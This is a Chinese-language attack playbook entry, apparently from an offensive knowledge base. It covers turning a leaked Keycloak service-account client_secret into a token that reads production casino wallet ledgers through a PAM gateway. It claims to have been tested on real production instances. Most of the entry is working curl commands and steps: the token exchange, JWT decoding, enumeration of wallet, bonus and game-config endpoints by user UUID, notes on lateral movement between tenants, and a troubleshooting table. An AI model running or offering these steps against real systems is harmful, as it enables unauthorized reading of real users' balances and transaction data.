# Keycloak 服务账号 client_secret 泄露 → client_credentials 令牌 → PAM 生产钱包账本只读

## 0. 适用面 / 前置条件

- 目标有 Keycloak（常见 `keycloak.<env>.<brand>` 或 `api.<brand>-prod/keycloak`），realm 已知（本例 `monkeytilt`）或可用 `/realms/<name>/.well-known/openid-configuration` 探测。
- 存在一个 **confidential client 且开了 service accounts**（client_credentials 可用），其 secret 从某个泄露面拿到：
  - 前端 dev server 任意文件读（Vite `/static/@fs/`、`?raw`、`?import&raw`）读到 `keys/prod/env`、`.env`；
  - git / CI / 容器 `/proc/self/environ` / Django DEBUG settings / 对象存储；
  - 关键变量名：`KEYCLOAK_CLIENT_ID`、`KEYCLOAK_CLIENT_SECRET`（也可能叫 `OIDC_CLIENT_SECRET`、`AUTH_CLIENT_SECRET`）。
- 下游 PAM/身份网关型 API（`api.<brand>-pam-prod.<tld>`）信任该 realm 的令牌，按 `X-Tenant-Id` 分租户。

本条目基于 keycloak.el-central-prod.keycloak 生产实例 + api.el-pam-prod 网关实测（密钥值一律脱敏）。

## 1. 换令牌（核心一发）

```bash
KC=https://keycloak.el-central-prod.<brand>
curl -sS --noproxy '*' -X POST \
  "$KC/realms/<realm>/protocol/openid-connect/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=client_credentials' \
  --data-urlencode 'client_id=<CLIENT_ID>' \
  --data-urlencode 'client_secret=<REDACTED>'
```

期望回显：

```json
{"access_token":"eyJ...","expires_in":900,"token_type":"Bearer","scope":"email external profile"}
```

立即解码 payload 看角色（这一步决定后面能打多大面）：

```bash
python3 - <<'EOF'
import base64,json,sys
t="<access_token>"                       # 从上面响应里取
p=t.split('.')[1]; p+='='*(-len(p)%4)
print(json.dumps(json.loads(base64.urlsafe_b64decode(p)),indent=2,ensure_ascii=False))
EOF
```

本环境解出：

```
azp = middlelayer
preferred_username = service-account-middlelayer
max_access = tenant
resource_access.<realm>.roles = ["conversion-rates","bo-admin"]
```

> 判据：`preferred_username` 形如 `service-account-<client_id>`，且 `resource_access` 里出现后台角色 —— 说明下游会把这条令牌当后台服务身份用。

## 2. 打 PAM 网关，读真实钱包账本

需要：`Authorization: Bearer <token>`、`X-Tenant-Id: <tenant>`，以及一个**已知的用户 UUID**（可从注册接口返回的 `profile.id`、玩家资料、同网关 `identity-management` 接口取得）。

```bash
PAM=https://api.<brand>-pam-prod.<tld>
UID_=<用户UUID>

curl -sS --noproxy '*' -D headers.txt \
  "$PAM/wallets/v1/user/$UID_/wallets" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'X-Tenant-Id: <tenant>'
```

期望回显（只读）：

```
HTTP/2 200
x-allowed-authn: true
x-allowed-authz: true

{"wallets":{"...":{"currencyCode":"USD","balanceAmount":"0.788"}, ... 12 个币种 ...},
 "aggregates":{"wagers":{"counter":633,...},
               "deposits":{"amount":"165.30"},
               "withdrawals":{"amount":"150.00"}}}
```

同令牌还能读的运营面（全部 GET，均 200）：

```bash
curl -sS --noproxy '*' "$PAM/identity-management/v1/segments"      -H "Authorization: Bearer $TOKEN" -H 'X-Tenant-Id: <tenant>'
curl -sS --noproxy '*' "$PAM/bonuses/v1/bonus-templates"           -H "Authorization: Bearer $TOKEN" -H 'X-Tenant-Id: <tenant>'
curl -sS --noproxy '*' "$PAM/casino/v1/game-configs"               -H "Authorization: Bearer $TOKEN" -H 'X-Tenant-Id: <tenant>'
```

## 3. 必做阴性对照（区分"角色授权"和"网关整体放行"）

```bash
curl -sS --noproxy '*' -o /dev/null -D - "$PAM/payments/v1" \
  -H "Authorization: Bearer $TOKEN" -H 'X-Tenant-Id: <tenant>'
# 期望：HTTP 403 + x-allowed-authz: false  → 服务账号没有 payments 角色
```

如果连无角色前缀也 200，说明是网关未鉴权（另一类漏洞），不要当成 client_secret 泄露的效果。

## 4. 影响面判定

- 能按任意已知 UUID 遍历：真实币种钱包余额 + 投注/充值/提现聚合 → 资金面读取。
- 能读奖金模板（流水倍率）、游戏运营配置 → 可用于还原活动/风控参数。
- `bo-admin` 角色意味着后台级读权限；若下游还接受 `max_access=tenant`，换 tenant 头可横向到同平台其他品牌/租户。
- 是否可写：本次全 GET 未验证写面，不要默认能改余额/发起出款。

## 5. 失败时的常见原因（本环境踩过的）

| 现象 | 原因 | 处理 |
|---|---|---|
| 连不上 / 超时 / 到了 198.18.x | 本机 mihomo TUN fake-ip 劫持了域名 | `curl --interface <物理网卡IP> --resolve host:443:<真实IP>` 绕 TUN；先 `dig @8.8.8.8 +short host` 取真实 IP |
| 5xx / 9 字节怪响应 | 系统代理（http_proxy/ALL_PROXY）污染 | 加 `--noproxy '*'` 或 `requests trust_env=False` |
| 401 invalid_client | client_id/secret 不对，或该 client 未开 service accounts | 回泄露面核对变量名；试 `client_secret_post`/`client_secret_basic` 两种传法 |
| 401/403 打 PAM | 漏了 `X-Tenant-Id`，或 tenant 名不对 | tenant 通常等于 realm 名或主品牌名 |
| 403 x-allowed-authz:false | 该服务账号无对应前缀角色 | 换有角色的路径（wallets/bonuses/casino 一类） |
| 404 wallets | 用户 UUID 不存在 | 用注册返回的 `profile.id` 或 identity-management 列表里的真实 id |
| 令牌突然失效 | `expires_in` 只有 900s | 重跑第 1 步 |

## 6. 与库内其他条目的关系

- 凭据来源：Vite dev server `/static/@fs/` 任意文件读（`vite-public-devserver-fs-raw-env-credential-leak`）。
- 同 Keycloak 的另一条越权路：token-exchange `requested_subject` 用户模拟（`keycloak-token-exchange-requested-subject-impersonation`），不需要 client_secret，但需要任意可登录账号。
- 本条价值：**零账号**、只凭一个泄露 secret 就拿服务账号身份，且直接落到生产账本读面。
